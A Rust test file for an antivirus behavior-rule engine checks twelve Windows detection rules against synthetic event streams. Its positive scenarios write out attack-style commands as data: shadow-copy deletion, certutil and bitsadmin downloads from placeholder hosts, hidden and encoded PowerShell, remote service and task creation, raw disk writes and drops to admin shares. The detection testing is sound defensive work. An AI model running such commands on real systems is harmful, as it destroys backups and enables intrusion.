// SPDX-License-Identifier: AGPL-3.0-or-later
// SPDX-FileCopyrightText: 2026 Bekir <195922150+Bekir5959@users.noreply.github.com>
//! The shipped rule pack (`rules/behavior/`): every rule's positive scenarios must raise it and
//! every negative scenario must not. Scenarios are synthetic event streams (platform-neutral);
//! the test names come from each rule's `tests.positive` / `tests.negative`.

// Test helpers outside `#[test]` functions: panics and plain arithmetic are fine here.
#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::indexing_slicing,
    clippy::arithmetic_side_effects
)]

use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::path::PathBuf;

use av_behavior::{
    DeviceMap, Engine, EngineConfig, Event, EventKind, EventSource, ProcessKey, RuleSet,
};

const SEC: u64 = 10_000_000;

fn pack_dir() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules/behavior")
}

/// Builds a synthetic event stream with increasing timestamps.
#[derive(Default)]
struct Stream {
    t: u64,
    events: Vec<Event>,
    keys: HashMap<u32, ProcessKey>,
}

impl Stream {
    fn new() -> Self {
        let mut s = Self {
            t: 1_000 * SEC,
            ..Self::default()
        };
        s.start(4, 0, r"C:\Windows\System32\smss.exe", "smss.exe");
        s.start(500, 4, r"C:\Windows\explorer.exe", "explorer.exe");
        s
    }

    fn key(&self, pid: u32) -> ProcessKey {
        self.keys.get(&pid).copied().unwrap_or(ProcessKey::NONE)
    }

    fn push(&mut self, process: ProcessKey, kind: EventKind) {
        self.t += SEC / 10;
        self.events.push(Event {
            time: self.t,
            process,
            thread_id: None,
            kind,
            source: EventSource::Synthetic,
        });
    }

    fn start(&mut self, pid: u32, parent: u32, image: &str, cmd: &str) -> &mut Self {
        let key = ProcessKey {
            pid,
            start_time: self.t + SEC / 10,
        };
        self.keys.insert(pid, key);
        let parent = self.key(parent);
        self.push(
            key,
            EventKind::ProcessStart {
                parent,
                image: image.into(),
                command_line: cmd.into(),
                command_line_truncated: false,
                integrity: None,
                session_id: Some(1),
                user_sid: None,
                creator: None,
            },
        );
        self
    }

    fn reg_set(&mut self, pid: u32, key: &str, value: &str) -> &mut Self {
        let p = self.key(pid);
        self.push(
            p,
            EventKind::RegistrySetValue {
                key: key.into(),
                value: value.into(),
                data_preview: Some(r"C:\Users\u\AppData\x.exe".into()),
            },
        );
        self
    }

    fn rename(&mut self, pid: u32, from: &str, to: &str) -> &mut Self {
        let p = self.key(pid);
        self.push(
            p,
            EventKind::FileRename {
                from: from.into(),
                to: to.into(),
            },
        );
        self
    }

    fn reg_set_data(&mut self, pid: u32, key: &str, value: &str, data: &str) -> &mut Self {
        let p = self.key(pid);
        self.push(
            p,
            EventKind::RegistrySetValue {
                key: key.into(),
                value: value.into(),
                data_preview: Some(data.into()),
            },
        );
        self
    }

    fn write(&mut self, pid: u32, path: &str) -> &mut Self {
        let p = self.key(pid);
        self.push(p, EventKind::FileWrite { path: path.into() });
        self
    }

    fn create(&mut self, pid: u32, path: &str) -> &mut Self {
        let p = self.key(pid);
        self.push(p, EventKind::FileCreate { path: path.into() });
        self
    }

    fn connect(&mut self, pid: u32, remote: &str) -> &mut Self {
        let p = self.key(pid);
        self.push(
            p,
            EventKind::NetworkConnect {
                transport: av_behavior::Transport::Tcp,
                local: "10.1.1.5:51000".parse().unwrap(),
                remote: remote.parse().unwrap(),
            },
        );
        self
    }

    fn office(&mut self) -> &mut Self {
        self.start(
            600,
            500,
            r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
            r#""WINWORD.EXE" /n "C:\Users\u\Downloads\invoice.docm""#,
        )
    }

    fn renames(&mut self, n: usize, ext: impl Fn(usize) -> String, gap_ms: u64) -> &mut Self {
        self.start(
            700,
            500,
            r"C:\Users\u\AppData\Local\Temp\tool.exe",
            "tool.exe",
        );
        for i in 0..n {
            let from = format!(r"C:\Users\u\Documents\file{i}.docx");
            let to = format!(r"C:\Users\u\Documents\file{i}.{}", ext(i));
            self.rename(700, &from, &to);
            self.t += gap_ms * SEC / 1000;
        }
        self
    }
}

fn scenarios() -> BTreeMap<&'static str, Vec<Event>> {
    let sys = r"C:\Windows\System32\";
    let mut m = BTreeMap::new();
    let mut add = |name: &'static str, f: &dyn Fn(&mut Stream)| {
        let mut s = Stream::new();
        f(&mut s);
        m.insert(name, s.events);
    };
    // B-0001
    add("office-spawns-powershell", &|s| {
        s.office().start(
            601,
            600,
            &format!(r"{sys}WindowsPowerShell\v1.0\powershell.exe"),
            "powershell -nop -w hidden -c iex(x)",
        );
    });
    add("office-spawns-wscript", &|s| {
        s.office().start(
            601,
            600,
            &format!(r"{sys}WScript.exe"),
            r"wscript C:\Users\u\a.js",
        );
    });
    add("office-spawns-splwow64", &|s| {
        s.office()
            .start(601, 600, r"C:\Windows\splwow64.exe", "splwow64.exe 12288");
    });
    add("explorer-spawns-powershell", &|s| {
        s.start(
            601,
            500,
            &format!(r"{sys}WindowsPowerShell\v1.0\powershell.exe"),
            "powershell",
        );
    });
    // B-0002
    add("vssadmin-delete-shadows", &|s| {
        s.start(
            610,
            500,
            &format!(r"{sys}vssadmin.exe"),
            r#"vssadmin.exe "Delete" Shadows /All /Quiet"#,
        );
    });
    add("wmic-shadowcopy-delete", &|s| {
        s.start(
            610,
            500,
            &format!(r"{sys}wbem\WMIC.exe"),
            "wmic shadowcopy delete /nointeractive",
        );
    });
    add("vssadmin-list-shadows", &|s| {
        s.start(
            610,
            500,
            &format!(r"{sys}vssadmin.exe"),
            "vssadmin list shadows",
        );
    });
    add("wmic-shadowcopy-list", &|s| {
        s.start(
            610,
            500,
            &format!(r"{sys}wbem\WMIC.exe"),
            "wmic shadowcopy list brief",
        );
    });
    // B-0003
    let run = r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\Software\Microsoft\Windows\CurrentVersion\Run";
    add("run-key-write-hkcu", &|s| {
        s.start(620, 500, r"C:\Users\u\AppData\Local\Temp\x.exe", "x.exe")
            .reg_set(620, run, "Updater");
    });
    add("runonce-key-write-hklm", &|s| {
        s.start(620, 500, r"C:\Users\u\AppData\Local\Temp\x.exe", "x.exe")
            .reg_set(
                620,
                r"\REGISTRY\MACHINE\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce",
                "Once",
            );
    });
    add("run-key-lookalike-write", &|s| {
        s.start(620, 500, r"C:\Users\u\AppData\Local\Temp\x.exe", "x.exe")
            .reg_set(620, &format!("{run}Notification"), "Updater");
    });
    add("unrelated-key-write", &|s| {
        s.start(620, 500, r"C:\Users\u\AppData\Local\Temp\x.exe", "x.exe")
            .reg_set(
                620,
                r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\Software\Vendor\App",
                "Theme",
            );
    });
    // B-0004
    add("powershell-encodedcommand", &|s| {
        s.start(
            630,
            500,
            &format!(r"{sys}WindowsPowerShell\v1.0\powershell.exe"),
            "powershell.exe -NoProfile \u{2013}EncodedCommand ZQBjAGgAbwAgAGgAaQA=",
        );
    });
    add("pwsh-enc-abbreviation", &|s| {
        s.start(
            630,
            500,
            r"C:\Program Files\PowerShell\7\pwsh.exe",
            "pwsh -w hidden -Enc ZQBjAGgAbwAgAGgAaQA=",
        );
    });
    add("powershell-plain-command", &|s| {
        s.start(
            630,
            500,
            &format!(r"{sys}WindowsPowerShell\v1.0\powershell.exe"),
            r#"powershell.exe -NoProfile -Command "Get-Date""#,
        );
    });
    add("powershell-execution-policy", &|s| {
        s.start(
            630,
            500,
            &format!(r"{sys}WindowsPowerShell\v1.0\powershell.exe"),
            r"powershell.exe -ExecutionPolicy Bypass -File C:\scripts\backup.ps1",
        );
    });
    // B-0005
    add("rename-burst-new-extension", &|s| {
        s.renames(25, |_| "locked".into(), 100);
    });
    add("rename-burst-same-extension", &|s| {
        s.start(700, 500, r"C:\Tools\renamer.exe", "renamer.exe");
        for i in 0..40 {
            s.rename(
                700,
                &format!(r"C:\Users\u\Pictures\IMG_{i}.jpg"),
                &format!(r"C:\Users\u\Pictures\holiday-{i}.jpg"),
            );
        }
    });
    add("rename-few-new-extension", &|s| {
        s.renames(5, |_| "locked".into(), 100);
    });
    add("rename-burst-mixed-extensions", &|s| {
        s.renames(40, |i| format!("ext{i}"), 100);
    });
    add("rename-burst-too-slow", &|s| {
        // 25 renames, but spread over 50 seconds (> 30 s window for any 20 of them).
        s.renames(25, |_| "locked".into(), 2_000);
    });
    // B-0006
    add("certutil-urlcache-download", &|s| {
        s.start(
            640,
            500,
            &format!(r"{sys}certutil.exe"),
            "certutil.exe -urlcache -split -f http://198.51.100.7/a.txt a.exe",
        );
    });
    add("bitsadmin-transfer-download", &|s| {
        s.start(
            640,
            500,
            &format!(r"{sys}bitsadmin.exe"),
            r"bitsadmin /transfer job /download /priority high https://example.invalid/a C:\x\a.exe",
        );
    });
    add("certutil-hashfile", &|s| {
        s.start(
            640,
            500,
            &format!(r"{sys}certutil.exe"),
            r"certutil -hashfile C:\x\setup.exe SHA256",
        );
    });
    add("bitsadmin-list", &|s| {
        s.start(
            640,
            500,
            &format!(r"{sys}bitsadmin.exe"),
            "bitsadmin /list /allusers",
        );
    });
    // B-0007
    add("raw-disk-write-nt-name", &|s| {
        s.start(650, 500, r"C:\Users\u\Downloads\wiper.exe", "wiper.exe")
            .write(650, r"\Device\Harddisk1\DR1");
    });
    add("raw-disk-write-win32-name", &|s| {
        s.start(650, 500, r"C:\Users\u\Downloads\wiper.exe", "wiper.exe")
            .write(650, r"\\.\PhysicalDrive0");
    });
    add("volume-file-write", &|s| {
        s.start(650, 500, r"C:\Tools\editor.exe", "editor.exe")
            .write(650, r"\Device\HarddiskVolume12\Users\u\dr1.txt")
            .write(650, r"\Device\HarddiskVolume3\data\DR1")
            .write(650, r"C:\data\physicaldrive1.txt");
    });
    add("raw-disk-read-only", &|s| {
        // Reading a raw disk leaves no write event; the tool only writes its own log file.
        s.start(
            650,
            500,
            r"C:\Tools\diskinfo.exe",
            r"diskinfo.exe \\.\PhysicalDrive0",
        )
        .write(650, r"C:\Tools\diskinfo.log");
    });
    // B-0008
    let svc = r"\REGISTRY\MACHINE\SYSTEM\ControlSet001\Services\EvilDrv";
    add("driver-service-user-path", &|s| {
        s.start(
            660,
            500,
            r"C:\Users\u\AppData\Local\Temp\loader.exe",
            "loader.exe",
        )
        .reg_set_data(660, svc, "Type", "1")
        .reg_set_data(
            660,
            svc,
            "ImagePath",
            r"\??\C:\Users\u\AppData\Local\Temp\evil.sys",
        );
    });
    add("driver-service-user-hive", &|s| {
        let k = r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\System\CurrentControlSet\Services\EvilDrv";
        s.start(660, 500, r"C:\ProgramData\x\loader.exe", "loader.exe")
            .reg_set_data(660, k, "ImagePath", r"\??\C:\ProgramData\x\evil.sys")
            .reg_set_data(660, k, "Type", "1");
    });
    add("user-mode-service-user-path", &|s| {
        s.start(660, 500, r"C:\Users\u\Downloads\setup.exe", "setup.exe")
            .reg_set_data(660, svc, "Type", "16")
            .reg_set_data(
                660,
                svc,
                "ImagePath",
                r"C:\Users\u\AppData\Local\App\svc.exe",
            );
    });
    add("driver-service-system32-drivers", &|s| {
        s.start(660, 500, r"C:\Windows\System32\drvinst.exe", "drvinst.exe")
            .reg_set_data(660, svc, "Type", "1")
            .reg_set_data(
                660,
                svc,
                "ImagePath",
                r"\SystemRoot\System32\drivers\vendor.sys",
            );
    });
    // B-0009
    add("autorun-inf-drive-root", &|s| {
        s.start(670, 500, r"C:\Users\u\AppData\Roaming\w.exe", "w.exe")
            .create(670, r"E:\autorun.inf")
            .write(670, r"E:\autorun.inf");
    });
    add("autorun-inf-unmapped-volume-root", &|s| {
        s.start(670, 500, r"C:\Users\u\AppData\Roaming\w.exe", "w.exe")
            .write(670, r"\Device\HarddiskVolume17\AUTORUN.INF");
    });
    add("autorun-inf-in-folder", &|s| {
        s.start(670, 500, r"C:\Tools\builder.exe", "builder.exe")
            .create(670, r"E:\installer\autorun.inf")
            .write(670, r"\Device\HarddiskVolume17\cd\autorun.inf");
    });
    add("other-file-volume-root", &|s| {
        s.start(670, 500, r"C:\Tools\builder.exe", "builder.exe")
            .create(670, r"E:\readme.txt")
            .write(670, r"E:\autorun.txt");
    });
    // B-0010
    add("smb-fanout-many-hosts", &|s| {
        s.start(
            680,
            500,
            r"C:\Users\u\AppData\Local\Temp\worm.exe",
            "worm.exe",
        );
        for i in 1..=12 {
            s.connect(680, &format!("10.1.1.{i}:445"));
        }
    });
    add("smb-many-connections-one-host", &|s| {
        s.start(680, 500, r"C:\Windows\explorer.exe", "explorer.exe");
        for _ in 0..30 {
            s.connect(680, "10.1.1.2:445");
        }
    });
    add("https-fanout-many-hosts", &|s| {
        s.start(
            680,
            500,
            r"C:\Program Files\Browser\browser.exe",
            "browser.exe",
        );
        for i in 1..=30 {
            s.connect(680, &format!("198.51.100.{i}:443"));
        }
    });
    add("smb-fanout-too-slow", &|s| {
        s.start(680, 500, r"C:\Tools\inventory.exe", "inventory.exe");
        for i in 1..=12 {
            s.connect(680, &format!("10.1.1.{i}:135"));
            s.t += 10 * SEC;
        }
    });
    // B-0011
    add("sc-remote-create", &|s| {
        s.start(
            690,
            500,
            &format!(r"{sys}sc.exe"),
            r#"sc.exe \\fileserver create upd binPath= "C:\Windows\Temp\u.exe""#,
        );
    });
    add("schtasks-remote-create", &|s| {
        s.start(
            690,
            500,
            &format!(r"{sys}schtasks.exe"),
            r"schtasks /Create /S 10.1.1.20 /TN upd /TR C:\Windows\Temp\u.exe /SC ONCE /ST 00:00",
        );
    });
    add("wmic-remote-process-create", &|s| {
        s.start(
            690,
            500,
            &format!(r"{sys}wbem\WMIC.exe"),
            r#"wmic /node:10.1.1.20 process call create "C:\Windows\Temp\u.exe""#,
        );
    });
    add("sc-local-create", &|s| {
        s.start(
            690,
            500,
            &format!(r"{sys}sc.exe"),
            r#"sc.exe create vendorsvc binPath= "C:\Program Files\Vendor\svc.exe""#,
        );
    });
    add("schtasks-remote-query", &|s| {
        s.start(
            690,
            500,
            &format!(r"{sys}schtasks.exe"),
            "schtasks /Query /S 10.1.1.20 /FO LIST",
        );
    });
    add("wmic-remote-process-list", &|s| {
        s.start(
            690,
            500,
            &format!(r"{sys}wbem\WMIC.exe"),
            "wmic /node:10.1.1.20 process list brief",
        );
    });
    // B-0012
    add("exe-to-admin-share-unc", &|s| {
        s.start(
            700,
            500,
            r"C:\Users\u\AppData\Local\Temp\mover.exe",
            "mover.exe",
        )
        .create(700, r"\\10.1.1.20\ADMIN$\psexesvc.exe");
    });
    add("exe-to-hidden-share-mup", &|s| {
        s.start(
            700,
            500,
            r"C:\Users\u\AppData\Local\Temp\mover.exe",
            "mover.exe",
        )
        .write(700, r"\Device\Mup\10.1.1.20\C$\Windows\Temp\payload.dll");
    });
    add("exe-to-normal-share", &|s| {
        s.start(700, 500, r"C:\Windows\explorer.exe", "explorer.exe")
            .create(700, r"\\fileserver\installers\setup.exe")
            .write(700, r"\Device\Mup\fileserver\public\tool.exe");
    });
    add("document-to-admin-share", &|s| {
        s.start(700, 500, r"C:\Windows\explorer.exe", "explorer.exe")
            .create(700, r"\\10.1.1.20\C$\Users\u\report.docx")
            .write(700, r"\Device\Mup\10.1.1.20\ADMIN$\Temp\notes.txt");
    });
    m
}

fn run(rules: &RuleSet, events: &[Event]) -> BTreeSet<String> {
    let mut e = Engine::new(rules.clone(), EngineConfig::default(), DeviceMap::new()).unwrap();
    let mut hit = BTreeSet::new();
    for ev in events {
        for a in e.process(ev) {
            assert_eq!(a.signal.id, a.rule_id);
            assert!(!a.signal.attack.is_empty());
            assert!(!a.matched.is_empty());
            hit.insert(a.rule_id);
        }
    }
    assert_eq!(e.metrics().events, events.len() as u64);
    hit
}

#[test]
fn rule_pack_has_the_twelve_rules() {
    let rules = RuleSet::load_dir(&pack_dir()).unwrap();
    let ids: Vec<&str> = rules.rules().iter().map(|r| r.id.as_str()).collect();
    assert_eq!(
        ids,
        [
            "B-0001", "B-0002", "B-0003", "B-0004", "B-0005", "B-0006", "B-0007", "B-0008",
            "B-0009", "B-0010", "B-0011", "B-0012"
        ]
    );
}

#[test]
fn every_rule_positive_and_negative_scenario() {
    let rules = RuleSet::load_dir(&pack_dir()).unwrap();
    let scenarios = scenarios();
    let mut used = BTreeSet::new();
    for rule in rules.rules() {
        for name in &rule.tests.positive {
            let events = scenarios
                .get(name.as_str())
                .unwrap_or_else(|| panic!("{}: missing scenario {name}", rule.id));
            let hit = run(&rules, events);
            assert!(
                hit.contains(&rule.id),
                "{}: positive {name} not raised ({hit:?})",
                rule.id
            );
            used.insert(name.as_str());
        }
        for name in &rule.tests.negative {
            let events = scenarios
                .get(name.as_str())
                .unwrap_or_else(|| panic!("{}: missing scenario {name}", rule.id));
            let hit = run(&rules, events);
            assert!(
                !hit.contains(&rule.id),
                "{}: negative {name} raised it",
                rule.id
            );
            used.insert(name.as_str());
        }
    }
    let defined: BTreeSet<&str> = scenarios.keys().copied().collect();
    assert_eq!(defined, used, "every scenario is tied to a rule");
}

#[test]
fn negative_scenarios_raise_nothing_at_all() {
    // Stronger than per-rule negatives: the benign streams raise no rule of the pack.
    let rules = RuleSet::load_dir(&pack_dir()).unwrap();
    let scenarios = scenarios();
    for name in [
        "office-spawns-splwow64",
        "vssadmin-list-shadows",
        "wmic-shadowcopy-list",
        "unrelated-key-write",
        "powershell-plain-command",
        "powershell-execution-policy",
        "rename-burst-same-extension",
        "certutil-hashfile",
        "bitsadmin-list",
        "volume-file-write",
        "raw-disk-read-only",
        "user-mode-service-user-path",
        "driver-service-system32-drivers",
        "autorun-inf-in-folder",
        "other-file-volume-root",
        "smb-many-connections-one-host",
        "https-fanout-many-hosts",
        "smb-fanout-too-slow",
        "sc-local-create",
        "schtasks-remote-query",
        "wmic-remote-process-list",
        "exe-to-normal-share",
        "document-to-admin-share",
    ] {
        let hit = run(&rules, &scenarios[name]);
        assert!(hit.is_empty(), "{name} raised {hit:?}");
    }
}

#[test]
fn office_macro_chain_reaches_malicious_with_two_rules() {
    // Word starts PowerShell with an encoded command: B-0001 (60) + B-0004 (50) on the same
    // subject → 110 ≥ 100 → Malicious. Either rule alone stays Suspicious.
    let rules = RuleSet::load_dir(&pack_dir()).unwrap();
    let mut s = Stream::new();
    s.office().start(
        601,
        600,
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "powershell -enc ZQBjAGgAbwA=",
    );
    let mut e = Engine::new(rules, EngineConfig::default(), DeviceMap::new()).unwrap();
    let alerts: Vec<_> = s.events.iter().flat_map(|ev| e.process(ev)).collect();
    assert_eq!(alerts.len(), 2);
    assert_eq!(alerts[0].decision.verdict, av_core::Verdict::Suspicious);
    let last = alerts.last().unwrap();
    assert_eq!(last.decision.verdict, av_core::Verdict::Malicious);
    assert_eq!(last.decision.score, 110);
    assert_eq!(e.decision(&s.key(601)).verdict, av_core::Verdict::Malicious);
}
